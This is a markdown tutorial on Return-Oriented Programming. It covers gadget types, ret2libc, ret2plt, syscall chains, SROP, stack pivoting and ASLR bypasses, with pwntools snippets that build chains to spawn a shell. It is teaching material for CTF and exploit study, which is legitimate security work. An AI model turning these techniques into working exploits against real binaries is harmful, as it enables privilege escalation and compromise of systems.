# ROP Chain Construction

Return-Oriented Programming bypasses NX/DEP (non-executable stack) by chaining together existing code snippets ("gadgets") that already live in executable memory. Each gadget ends in a `ret` instruction, which pivots execution to the next address on the stack.

---

## Why ROP Is Still Relevant

Stack canaries stop classic stack overflows. NX stops shellcode on the stack. ASLR randomizes addresses. But:

- **ROP defeats NX**: gadgets are in already-executable memory (libc, the binary itself)
- **ASLR is bypassable**: leaks, partial overwrites, brute force on 32-bit, ret2plt
- **Stack canaries are leakable**: format strings, off-by-one reads, heap corruption exposing stack

Modern exploit chains typically combine an information leak (to defeat ASLR) with ROP (to defeat NX). The heap exploitation techniques in `heap-exploitation.md` often provide the leak primitive; ROP provides the execution primitive.

---

## Gadget Types

### Essential Gadgets

```asm
pop rdi ; ret       # load arg1 for x86_64 System V ABI
pop rsi ; ret       # load arg2
pop rdx ; ret       # load arg3 (often missing alone, need pop rdx ; pop rbx ; ret)
pop rax ; ret       # load syscall number or function return value control
syscall             # raw syscall
ret                 # stack alignment gadget (needed before MOVAPS in SSE code)
```

### Stack Pivot Gadgets

When the overflow is small (not enough room for a full ROP chain), pivot to a controlled memory region:

```asm
xchg rsp, rax ; ret    # pivot stack to rax
mov rsp, rbp ; pop rbp ; ret  # classic epilogue pivot
leave ; ret            # equivalent: mov rsp, rbp ; pop rbp ; ret
add rsp, 0x?? ; ret    # skip over unwanted stack data
```

### Write-What-Where

```asm
mov [rdi], rsi ; ret   # write rsi into memory at rdi
mov [rax], rdx ; ret
```

Used to write `/bin/sh\0` into a writable memory region when no convenient string is available.

---

## ret2libc — The Classic Chain

Goal: call `system("/bin/sh")` without shellcode.

Requirements:
1. Libc base address (defeat ASLR via leak)
2. Address of `system()` in libc
3. Address of `/bin/sh` string in libc (or written to BSS)
4. `pop rdi ; ret` gadget to load the argument

Chain layout on stack:

```
[ pop rdi ; ret ]   ← overwrite saved return address
[ addr of "/bin/sh" ]
[ ret ]             ← alignment gadget (16-byte stack alignment for SSE)
[ addr of system() ]
```

The `ret` alignment gadget before `system()` is needed on Ubuntu 18.04+ because `system()` uses SSE instructions (`movaps`) that require 16-byte stack alignment. Without it, you get a SIGILL or SIGSEGV inside `system()` even with the correct arguments.

### Finding Libc Base via Leak

```python
# Using pwntools
from pwn import *

elf = ELF('./vuln')
libc = ELF('./libc.so.6')

# Use puts@PLT to print GOT entry for puts
# GOT entry reveals puts@libc runtime address → compute libc base

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
pop_rdi = 0x...  # find with ROPgadget or ropper

# Stage 1: leak puts address
chain = flat(
    pop_rdi, puts_got,
    puts_plt,
    elf.sym['main'],  # return to main for stage 2
)
```

---

## ret2plt and Lazy Binding

GOT/PLT is useful when ASLR is active but you need to call libc functions:

- **PLT stub** at a fixed address (no ASLR on the binary itself if no PIE)
- First call resolves the address; subsequent calls go directly to libc

If the binary is compiled without PIE, PLT addresses are fixed — you can call `puts@PLT`, `printf@PLT`, `read@PLT` etc. directly without a leak. This is `ret2plt`.

With PIE, you need a text segment leak first, then compute PLT from the binary base.

---

## Syscall ROP (ret2syscall)

When libc is unavailable or address unknown, use a raw syscall chain:

```python
# execve("/bin/sh", NULL, NULL) = syscall number 59 on x86_64

chain = flat(
    pop_rax, 59,         # SYS_execve
    pop_rdi, binsh_addr, # pathname
    pop_rsi, 0,          # argv = NULL
    pop_rdx, 0,          # envp = NULL
    syscall_gadget,
)
```

This requires `pop rax ; ret`, `pop rdi ; ret`, `pop rsi ; ret`, `pop rdx ; ret`, and `syscall` gadgets — usually all findable in libc or a large binary.

---

## SROP — Sigreturn-Oriented Programming

When gadgets are scarce (e.g., a tiny statically-linked binary), SROP uses the kernel's `sigreturn` syscall to load an arbitrary `sigcontext` struct (which contains all registers) from the stack.

One gadget + one syscall instruction is enough:

```
pop rax ; ret        → set rax = 15 (SYS_rt_sigreturn)
syscall              → triggers sigreturn
[sigcontext struct]  → kernel loads all registers from here
```

The `sigcontext` struct lets you set RIP, RSP, RDI, RSI, RDX — full control. You can chain SROP frames to build complex operations with minimal gadgets.

pwntools provides `SigreturnFrame()` to construct these frames.

---

## Stack Pivoting In Practice

Scenario: 8-byte overflow into saved return pointer, no space for a chain.

```
[pop rsp ; ret]
[addr of fake_stack in BSS/heap]
```

Then at `fake_stack`, lay out the full ROP chain. The pivot redirects RSP there, and the chain executes normally.

Common pivot gadgets:
- `leave ; ret` (found in most function epilogues)
- `xchg rsp, rax ; ret` (common in libc)
- `add rsp, N ; ret` (useful when there's known stack layout ahead)

---

## ASLR Bypass Techniques

| Technique | Works When |
|-----------|-----------|
| Info leak (format string, heap bug) | Binary has a read primitive |
| Partial overwrite | Only low bytes of return address overwritten (1.5 bytes = 4096 possibilities) |
| ret2plt | Binary is non-PIE |
| Brute force | 32-bit targets (1/256 chance per run, restart loops feasible) |
| Shared memory | Address visible in `/proc/self/maps` via SSRF or LFI in web context |

---

## Tools

| Tool | Use |
|------|-----|
| ROPgadget | Find gadgets: `ROPgadget --binary ./vuln --rop` |
| ropper | Alternative: cleaner output, search by semantic (`ropper -f vuln --search "pop rdi"`) |
| pwntools ROP | Automated chain building: `rop = ROP(elf); rop.call('system', [next(libc.search(b'/bin/sh'))])` |
| one_gadget | Find magic gadgets in libc that exec a shell with one call |
| checksec | Verify binary mitigations before choosing approach |

---

## Real Targets — Context

- **CTF Pwn challenges**: where ROP skills are developed and tested
- **CVE-2021-3156 (sudo Baron Samedit)**: heap-based buffer overflow in sudo, exploited with ROP for privilege escalation on Linux
- **CVE-2023-0179 (Linux kernel netfilter)**: integer overflow leading to heap OOB, exploited via ROP for local privilege escalation
- **Browser exploits**: JIT spray + ROP is the standard post-sandbox-escape technique in browser pwn

---

## References

- "Return-Oriented Programming: Exploits Without Code Injection" — Ryan Roemer et al.
- "SROP: Sigreturn-Oriented Programming" — Erik Bosman, Herbert Bos
- pwntools docs: https://docs.pwntools.com/en/stable/rop/rop.html
- ROPgadget: https://github.com/JonathanSalwan/ROPgadget
- one_gadget: https://github.com/david942j/one_gadget
